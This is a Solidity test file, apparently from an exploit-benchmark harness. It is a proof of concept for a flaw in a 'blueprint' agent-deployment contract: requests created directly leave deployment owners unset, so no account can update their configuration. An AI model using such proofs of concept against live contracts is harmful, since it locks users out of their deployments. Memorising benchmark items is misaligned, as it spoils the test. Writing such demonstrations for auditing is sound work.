// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L10_r1 is ExhibitHarness {
    address internal constant USER_A = address(0xA11CE);
    address internal constant USER_B = address(0xB0B);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createOwnedRequest(bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(USER_A);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        reqId = blueprint.getLatestDeploymentRequestID(USER_A);
        vm.prank(USER_B);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _createDirectRequest(bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(USER_A);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");
        reqId = blueprint.getLatestDeploymentRequestID(USER_A);
        vm.prank(USER_B);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _updateCall(bytes32 pid, bytes32 reqId, string memory cfg) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            reqId,
            cfg
        );
    }

    function exploit() internal override {
        _victim(USER_A);
        _attacker(USER_B);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupPayment();

        // Control: request created via createAgentWithToken records deploymentOwners.
        bytes32 pid1 = keccak256("project1");
        bytes32 req1 = _createOwnedRequest(pid1);

        vm.prank(USER_A);
        bool okBefore = _probe("updateConfig", address(blueprint), _updateCall(pid1, req1, "newconfig1"));
        assertTrue(okBefore, "before probe should succeed");

        // Buggy path: direct request leaves deploymentOwners unset.
        bytes32 pid2 = keccak256("project2");
        bytes32 req2 = _createDirectRequest(pid2);

        // Creator A cannot update.
        vm.prank(USER_A);
        bool okAfterA = _probe("updateConfig", address(blueprint), _updateCall(pid2, req2, "newconfig2"));
        assertFalse(okAfterA, "creator should be blocked from updating direct request");

        // Second account B also cannot update.
        vm.prank(USER_B);
        bool okAfterB = _probe("updateConfigB", address(blueprint), _updateCall(pid2, req2, "newconfig3"));
        assertFalse(okAfterB, "no account should be able to update when deploymentOwners unset");
    }
}
